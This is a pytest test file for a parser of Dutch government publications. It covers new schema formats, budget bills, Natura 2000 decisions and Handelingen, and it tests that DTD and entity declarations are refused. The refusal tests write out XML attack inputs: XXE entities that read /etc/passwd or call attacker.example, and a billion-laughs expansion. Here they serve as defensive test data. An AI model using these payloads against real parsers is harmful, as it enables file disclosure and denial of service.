"""The formats backfill run 20 could not parse (window 1, W40).

Run 20 failed 143 files (docs/sources/nl-op.md §5): the 2012-04-13 OP schema of the
budget papers, STOP `BesluitCompact-1.3.0`, a STOP `Kennisgeving` without a version, the
SDU `op-xsd-transitie` URL, one 2011 kamervraag that declares the officiele-publicaties
DTD, and ten deliberate refusals (renvooi and `wijzigactie="verwijder"`). Run 21 (window 2)
added the 2012-1 op-xsd schema of older Handelingen items and the transitie URL on SDU's
acceptance host. Each new shape has a golden fixture; its `note` says what was trimmed or
replaced.

The DTD is accepted narrowly: only `DTD_DOCTYPE`, byte for byte, in the prolog, with no
internal subset, is removed before the hardened reader (`nl_bwb/_xml.read_xml`, which is
unchanged) sees the file. Every other DOCTYPE and every ENTITY is still refused.
"""

from datetime import date

import pytest

from lawc.collectors.base import NormalizedDocument, ParseError, RawSnapshot
from lawc.collectors.nl_op.publication import (
    DTD_DOCTYPE,
    DTD_SCHEMA,
    declared_schema,
    parse_publication,
    schema_from_location,
    without_dtd,
)
from lawc.collectors.registry import RegisteredSource
from lawc.runs.replay import fixtures_of

BUDGET = "OP/2012-04-13"
COMPACT_1_3 = "stop-uitlevering/1.2.0/BesluitCompact-1.3.0"
NOTICE = "stop-uitlevering/1.2.0/Kennisgeving"
TRANSITIE = "op-xsd-transitie/2014-05-15"
HANDELINGEN_2012_1 = "op-xsd/2012-1"
UNDECLARED = "<none>"
REFUSED = "DOCTYPE or ENTITY"


def golden(nl_op: RegisteredSource, case: str) -> RawSnapshot:
    [fixture] = [f for f in fixtures_of(nl_op) if f.name == case]
    return fixture.raw_snapshot()


def with_body(raw: RawSnapshot, body: bytes) -> RawSnapshot:
    return RawSnapshot.from_bytes(
        raw.ref, body, source_url=raw.source_url, retrieved_at=raw.retrieved_at
    )


def parse_raw(nl_op: RegisteredSource, raw: RawSnapshot) -> NormalizedDocument:
    return parse_publication(raw, schema_versions=nl_op.config.schema_versions)


def parse(nl_op: RegisteredSource, case: str) -> NormalizedDocument:
    return parse_raw(nl_op, golden(nl_op, case))


def sniff(nl_op: RegisteredSource, raw: RawSnapshot) -> str | None:
    """What the run tallies for `raw` (`declared_schema_version`)."""
    return nl_op.create().declared_schema_version(raw)


def lines(document: NormalizedDocument, path: str) -> list[str]:
    [provision] = [p for p in document.provisions if p.path == path]
    return provision.text.split("\n")


@pytest.mark.parametrize(
    ("case", "name"),
    [
        ("kst_budget_bill", BUDGET),
        ("stcrt_stop_compact_1_3", COMPACT_1_3),
        ("stcrt_stop_kennisgeving_unversioned", NOTICE),
        ("stcrt_circulaire_transitie", TRANSITIE),
        ("kv_tk_questions_dtd", DTD_SCHEMA),
        ("h_tk_handelingen_2012_1", HANDELINGEN_2012_1),
    ],
)
def test_the_run_names_each_new_format_and_it_is_declared(
    nl_op: RegisteredSource, case: str, name: str
) -> None:
    raw = golden(nl_op, case)
    assert sniff(nl_op, raw) == name
    assert name in nl_op.config.schema_versions
    assert parse_raw(nl_op, raw).expression.schema_version == name


# --- OP/2012-04-13: the budget papers ---------------------------------------------------- #


def test_a_budget_bill_has_its_articles_and_its_begrotingsstaat(nl_op: RegisteredSource) -> None:
    """kst-37020-M-1, a Prinsjesdag 2027 budget bill: the preamble, three articles, then
    the closing and the begrotingsstaat table in one block."""
    document = parse(nl_op, "kst_budget_bill")
    assert document.work.type == "kamerstuk"
    assert document.expression.authoritative is False
    assert document.expression.published_on == date(2026, 9, 15)
    assert ("kamerstuk", "37020-M-1") in {(a.scheme, a.value) for a in document.work.aliases}
    assert [(p.path, p.number) for p in document.provisions] == [
        ("tekst-1", None),
        ("artikel-1", "1"),
        ("artikel-2", "2"),
        ("artikel-3", "3"),
        ("tekst-2", None),
    ]
    assert lines(document, "tekst-1")[-3].startswith("Allen, die deze zullen zien")
    closing = lines(document, "tekst-2")
    assert closing[:3] == [
        "Lasten en bevelen dat deze in het Staatsblad zal worden geplaatst en dat alle "
        "ministeries, autoriteiten, colleges en ambtenaren die zulks aangaat, aan de "
        "nauwkeurige uitvoering de hand zullen houden.",
        "Gegeven",
        "De Minister van Klimaat en Groene Groei,",
    ]
    assert "Beleidsartikelen | 772.177 | 772.177 | 0" in closing
    assert "2 | CO2-vrije gascentrales | 0 | 0 | 0" in closing  # inf inside a table cell
    assert closing[-1] == "7 | Onverdeeld | 0 | 0 | 0"


def test_a_subscript_continues_its_line(nl_op: RegisteredSource) -> None:
    """`inf` is a subscript inside a sentence (`CO<inf>2</inf>-uitstoot`, 168 times in the
    memoranda), not a line of its own."""
    raw = golden(nl_op, "kst_budget_bill")
    body = raw.body.replace(
        b"<al>De vaststelling van de begrotingsstaat geschiedt in duizenden euro's.</al>",
        b"<al>De CO<inf>2</inf>-uitstoot en de NO<inf>x</inf> dalen.</al>",
    )
    assert body != raw.body
    document = parse_raw(nl_op, with_body(raw, body))
    assert lines(document, "artikel-2") == ["De CO2-uitstoot en de NOx dalen."]


def test_a_memorandum_sized_provision_is_kept_whole(nl_op: RegisteredSource) -> None:
    """A budget memorandum's outermost `divisie` gives one provision of up to about
    954,000 characters (kst-37020-XII-2). It is real text and is kept whole (W40, Q1)."""
    raw = golden(nl_op, "kst_budget_bill")
    filler = "begrotingsartikel " * 55_000  # about 990,000 characters
    body = raw.body.replace(
        b"<al>De vaststelling van de begrotingsstaat geschiedt in duizenden euro's.</al>",
        f"<al>{filler}</al>".encode(),
    )
    document = parse_raw(nl_op, with_body(raw, body))
    [text] = lines(document, "artikel-2")
    assert text == filler.strip()
    assert len(text) > 950_000


# --- STOP: BesluitCompact-1.3.0 and the unversioned Kennisgeving ------------------------- #


def test_a_besluit_compact_1_3_annex_regulation_gives_real_article_units(
    nl_op: RegisteredSource,
) -> None:
    """stcrt-2026-33728, a Natura 2000 designation amendment: the decision's articles
    I-III, the closing, then the annex regulation's own articles (`WijzigBijlage` >
    `RegelingCompact`), the first real sample of that path. Roman and Arabic numbers do not
    collide, so every key is the article's number."""
    document = parse(nl_op, "stcrt_stop_compact_1_3")
    assert document.expression.source_format == "stop-xml"
    assert document.work.native_id == "stcrt-2026-33728"
    assert document.expression.title == (
        "Wijziging van het Aanwijzingsbesluit Natura 2000-gebied Friese Front"
    )
    assert [(p.path, p.number) for p in document.provisions] == [
        ("tekst-1", None),
        ("artikel-I", "I"),
        ("artikel-II", "II"),
        ("artikel-III", "III"),
        ("tekst-2", None),
        ("artikel-1", "1"),
        ("artikel-2", "2"),
        ("artikel-4", "4"),
        ("tekst-3", None),
    ]
    # Considerans and Afkondiging are lines of the preamble block.
    preamble = lines(document, "tekst-1")
    assert preamble[2].startswith("Gelet op artikel 4, eerste en tweede lid, van Richtlijn")
    assert preamble[-1] == "Besluit:"
    # The closing (with the placeholder for the signing official), then the annex heading.
    closing = lines(document, "tekst-2")
    assert "w.g. de directeur Visserij en Grote Wateren, drs. X. Voorbeeld" in closing
    assert closing[-2:] == [
        "Bijlage bij artikel I en II van het wijzigingsbesluit",
        "Aanwijzingsbesluit Natura 2000-gebied Friese Front",
    ]
    # Lid numbers prefix their member; a table row and a footnote stay in the article.
    [article] = [p for p in document.provisions if p.path == "artikel-1"]
    assert article.heading == "Aanwijzing Friese Front - Vogelrichtlijngebied"
    text = lines(document, "artikel-1")
    assert text[0].startswith("1 Als speciale beschermingszone")
    assert text[1].startswith("2 De speciale beschermingszone")
    assert "A199 | Zeekoet (Uria aalge)" in text
    assert text[-1].startswith("noot 1: Dit betreft een geconsolideerde versie")
    assert lines(document, "artikel-2")[0].startswith("1. Deze aanwijzing")
    # The annex's Bijlage heading and the explanatory note follow in one block.
    assert lines(document, "tekst-3")[:4] == [
        "Bijlage",
        "Nota van toelichting",
        "Toelichting bij het wijzigingsbesluit",
        "2. Vaststelling nieuwe tekst",
    ]


def test_an_unversioned_stop_notice_is_one_block(nl_op: RegisteredSource) -> None:
    """stcrt-2026-31060: a `Kennisgeving` with no `schemaversie`, otherwise the shape of
    the versioned one. A `br` ends its line, as in the address block."""
    document = parse(nl_op, "stcrt_stop_kennisgeving_unversioned")
    assert document.work.type == "staatscourant"
    assert document.expression.authoritative is True
    assert [p.path for p in document.provisions] == ["tekst-1"]
    text = lines(document, "tekst-1")
    assert text[0] == "Ontwerp projectbesluit ter inzage en zienswijzentermijn"
    address = text.index("Ministerie van Defensie")
    assert text[address : address + 5] == [
        "Ministerie van Defensie",
        "t.a.v. afd. Leefomgeving",
        "Nieuwe kazerne KCT",
        "Postbus 20701",
        "2500 ES Den Haag",
    ]
    assert "Zienswijze indienen" in text  # strong continues (and here fills) its line
    assert "Staatscourant" not in text


# --- the SDU op-xsd-transitie URL -------------------------------------------------------- #


@pytest.mark.parametrize(
    ("location", "version"),
    [
        (
            "http://schema.sdu.nl/schemas/koop/xsd/op-xsd-transitie/extern/2014-05-15/"
            "op-xsd-2014-05-15.xsd",
            TRANSITIE,
        ),
        # SDU's acceptance (test) host, as one published file of run 21 declares it.
        (
            "http://schema.acceptatie.sdu.nl/schemas/koop/xsd/op-xsd-transitie/extern/"
            "2014-05-15/op-xsd-2014-05-15.xsd",
            TRANSITIE,
        ),
        # The shape needs a URL, the "extern" directory, a date and an XSD file.
        (
            "op-xsd-transitie/extern/2014-05-15/op-xsd-2014-05-15.xsd",
            "op-xsd-transitie/extern/2014-05-15/op-xsd-2014-05-15.xsd",
        ),
        (
            "http://schema.sdu.nl/schemas/koop/xsd/op-xsd-transitie/intern/2014-05-15/op.xsd",
            "http://schema.sdu.nl/schemas/koop/xsd/op-xsd-transitie/intern/2014-05-15/op.xsd",
        ),
        (
            "http://schema.sdu.nl/schemas/koop/xsd/op-xsd-transitie/extern/latest/op.xsd",
            "http://schema.sdu.nl/schemas/koop/xsd/op-xsd-transitie/extern/latest/op.xsd",
        ),
        (
            "http://schema.sdu.nl/schemas/koop/xsd/op-xsd-transitie/extern/2014-05-15/op.dtd",
            "http://schema.sdu.nl/schemas/koop/xsd/op-xsd-transitie/extern/2014-05-15/op.dtd",
        ),
        # The budget papers' schema already had the repository's shape.
        (
            "https://repository.officiele-overheidspublicaties.nl/Schema/OP/2012-04-13/xsd/"
            "op-xsd-2012-04-13.xsd",
            BUDGET,
        ),
    ],
)
def test_the_transitie_location_names_op_xsd_transitie(location: str, version: str) -> None:
    assert schema_from_location(location) == version


def test_a_transitie_circulaire_is_one_block(nl_op: RegisteredSource) -> None:
    """stcrt-2019-66458-n1, a 2021 rectification of a 2019 notice: a `circulaire`."""
    document = parse(nl_op, "stcrt_circulaire_transitie")
    assert document.expression.published_on == date(2021, 8, 12)
    assert document.work.metadata["requires"] == "stcrt-2019-66458"
    assert [p.path for p in document.provisions] == ["tekst-1"]
    assert lines(document, "tekst-1")[1].startswith("In de Staatscourant van 2 december 2019")


# --- op-xsd/2012-1: older Handelingen items (run 21) ------------------------------------ #


def test_the_2012_1_location_names_op_xsd_2012_1() -> None:
    location = "http://technische-documentatie.oep.overheid.nl/schema/op-xsd-2012-1"
    assert schema_from_location(location) == HANDELINGEN_2012_1


def test_a_2012_1_handelingen_item_has_one_block_per_turn(nl_op: RegisteredSource) -> None:
    """h-tk-20192020-28-6, a 2019 plenary item: the item title, then one block per speaker's
    turn, each led by the speaker line."""
    document = parse(nl_op, "h_tk_handelingen_2012_1")
    assert document.work.type == "handelingen"
    assert document.expression.published_on == date(2020, 1, 16)
    assert document.expression.authoritative is False
    assert [p.path for p in document.provisions] == [
        "tekst-1",
        "spreekbeurt@1",
        "spreekbeurt@2",
        "spreekbeurt@3",
    ]
    assert lines(document, "spreekbeurt@2")[0] == "De heer Van Raan (PvdD):"
    assert lines(document, "spreekbeurt@3")[-1] == "Daartoe wordt besloten."


# --- the one DTD-declared file ----------------------------------------------------------- #


def test_a_dtd_declared_kamervraag_parses_as_op_dtd(nl_op: RegisteredSource) -> None:
    """kv-tk-2011Z11755 declares `DTD_DOCTYPE` with an empty internal subset and no XSD.
    It reads like the op-consolidated kamervragen: a heading block and four questions."""
    raw = golden(nl_op, "kv_tk_questions_dtd")
    assert DTD_DOCTYPE + b"[]>" in raw.body
    assert declared_schema(raw.body) == DTD_SCHEMA
    document = parse_raw(nl_op, raw)
    assert document.work.type == "kamervragen"
    assert document.expression.published_on == date(2011, 6, 6)
    assert [(p.path, p.number) for p in document.provisions] == [
        ("tekst-1", None),
        ("vraag-1", "1"),
        ("vraag-2", "2"),
        ("vraag-3", "3"),
        ("vraag-4", "4"),
    ]
    assert lines(document, "vraag-1")[-1] == "noot 1: de Stentor, 28 mei 2011."


@pytest.mark.parametrize(
    "prolog",
    [
        DTD_DOCTYPE + b">",  # no internal subset at all
        b'<?xml version="1.0"?>' + DTD_DOCTYPE + b"[]>",  # no BOM, no line break
    ],
)
def test_the_accepted_doctype_needs_no_bom_or_empty_subset(
    nl_op: RegisteredSource, prolog: bytes
) -> None:
    raw = golden(nl_op, "kv_tk_questions_dtd")
    rest = raw.body[raw.body.index(b"<officiele-publicatie>") :]
    body = prolog + b"\n" + rest
    assert without_dtd(body)[1] is True
    assert sniff(nl_op, with_body(raw, body)) == DTD_SCHEMA
    assert len(parse_raw(nl_op, with_body(raw, body)).provisions) == 5


_PUBLIC = b'"-//Overheid//Officiele publicaties 1.0//NL"'
_SYSTEM = b'"http://standaarden.overheid.nl/op/dtd/offpublicatie.dtd"'
_LAUGHS = (
    b'[<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">'
    b'<!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">]'
)


@pytest.mark.parametrize(
    ("prolog", "use"),
    [
        # The accepted DOCTYPE with an internal subset, or with an entity in it.
        (DTD_DOCTYPE + b"[<!ELEMENT officiele-publicatie ANY>]>", b""),
        (DTD_DOCTYPE + b'[<!ENTITY x "y">]>', b"&x;"),
        (DTD_DOCTYPE + b" []>", b""),  # not byte for byte
        # The accepted DOCTYPE outside the prolog: after a comment.
        (b"<!-- a comment -->\n" + DTD_DOCTYPE + b"[]>", b""),
        # Any other DOCTYPE: another public id, another system id, SYSTEM only, lower case.
        (
            b'<!DOCTYPE officiele-publicatie PUBLIC "-//Overheid//Officiele publicaties 2.0//NL" '
            + _SYSTEM
            + b">",
            b"",
        ),
        (
            b"<!DOCTYPE officiele-publicatie PUBLIC " + _PUBLIC + b' "file:///etc/passwd">',
            b"",
        ),
        (b"<!DOCTYPE officiele-publicatie SYSTEM " + _SYSTEM + b">", b""),
        (DTD_DOCTYPE.replace(b"<!DOCTYPE", b"<!doctype") + b">", b""),
        (b"<!DOCTYPE html>", b""),
        # XXE: an external entity, with and without the accepted ids around it.
        (b'<!DOCTYPE officiele-publicatie [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>', b"&xxe;"),
        (
            DTD_DOCTYPE + b'[<!ENTITY xxe SYSTEM "http://attacker.example/x">]>',
            b"&xxe;",
        ),
        # Billion laughs, with and without the accepted ids around it.
        (b"<!DOCTYPE officiele-publicatie " + _LAUGHS + b">", b"&lol3;"),
        (DTD_DOCTYPE + _LAUGHS + b">", b"&lol3;"),
    ],
)
def test_any_other_doctype_or_an_entity_is_still_refused(
    nl_op: RegisteredSource, prolog: bytes, use: bytes
) -> None:
    raw = golden(nl_op, "kv_tk_questions_dtd")
    rest = raw.body[raw.body.index(b"<officiele-publicatie>") :]
    rest = rest.replace(b"<al>Van welke factoren", b"<al>" + use + b"Van welke factoren", 1)
    body = b'\xef\xbb\xbf<?xml version="1.0" encoding="utf-8"?>\r\n' + prolog + b"\r\n" + rest
    hostile = with_body(raw, body)
    assert sniff(nl_op, hostile) == UNDECLARED
    with pytest.raises(ParseError, match=REFUSED):
        parse_raw(nl_op, hostile)
    # Were the name declared, the reader would still refuse the file.
    with pytest.raises(ParseError, match=REFUSED):
        parse_publication(hostile, schema_versions=(DTD_SCHEMA, UNDECLARED))


@pytest.mark.parametrize(
    "after",
    [
        b'<!ENTITY x "y">',
        DTD_DOCTYPE + b"[]>",
        b'<!DOCTYPE officiele-publicatie [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>',
    ],
)
def test_the_accepted_doctype_followed_by_another_declaration_is_refused(
    nl_op: RegisteredSource, after: bytes
) -> None:
    """Only the accepted DOCTYPE is removed; a second declaration after it reaches the
    hardened reader, which refuses the file. The run names what the prolog declares, so
    the file is a parse failure under the DTD's name, not drift."""
    raw = golden(nl_op, "kv_tk_questions_dtd")
    body = raw.body.replace(DTD_DOCTYPE + b"[]>", DTD_DOCTYPE + b"[]>\r\n" + after, 1)
    assert body != raw.body
    hostile = with_body(raw, body)
    assert sniff(nl_op, hostile) == DTD_SCHEMA
    with pytest.raises(ParseError, match=REFUSED):
        parse_raw(nl_op, hostile)


def test_without_dtd_removes_only_the_accepted_declaration() -> None:
    body = b'<?xml version="1.0"?>\n' + DTD_DOCTYPE + b"[]>\n<officiele-publicatie/>"
    assert without_dtd(body) == (b'<?xml version="1.0"?>\n\n<officiele-publicatie/>', True)
    other = b"<!DOCTYPE officiele-publicatie>\n<officiele-publicatie/>"
    assert without_dtd(other) == (other, False)


# --- what stays refused ------------------------------------------------------------------ #


@pytest.mark.parametrize(
    ("old", "new", "message"),
    [
        (
            b"<Al>Dit besluit treedt in werking een dag na publicatie.</Al>",
            b"<Al>Dit besluit treedt in werking <VerwijderdeTekst>morgen</VerwijderdeTekst>"
            b"<NieuweTekst>een dag na publicatie</NieuweTekst>.</Al>",
            "renvooi.*VerwijderdeTekst",
        ),
        (
            b"<row>",
            b'<row wijzigactie="verwijder">',
            "wijzigactie=.?verwijder",
        ),
    ],
)
def test_besluit_compact_1_3_renvooi_is_still_refused(
    nl_op: RegisteredSource, old: bytes, new: bytes, message: str
) -> None:
    """Four of run 20's thirteen `BesluitCompact-1.3.0` files carry renvooi or a removed
    row. With the model declared they are refusals, not drift: a rerun of window 1 counts
    fourteen refusals (with the ten `BesluitKlassiek` ones) and no drift from this list."""
    raw = golden(nl_op, "stcrt_stop_compact_1_3")
    body = raw.body.replace(old, new, 1)
    assert body != raw.body
    marked = with_body(raw, body)
    assert sniff(nl_op, marked) == COMPACT_1_3
    with pytest.raises(ParseError, match=message):
        parse_raw(nl_op, marked)
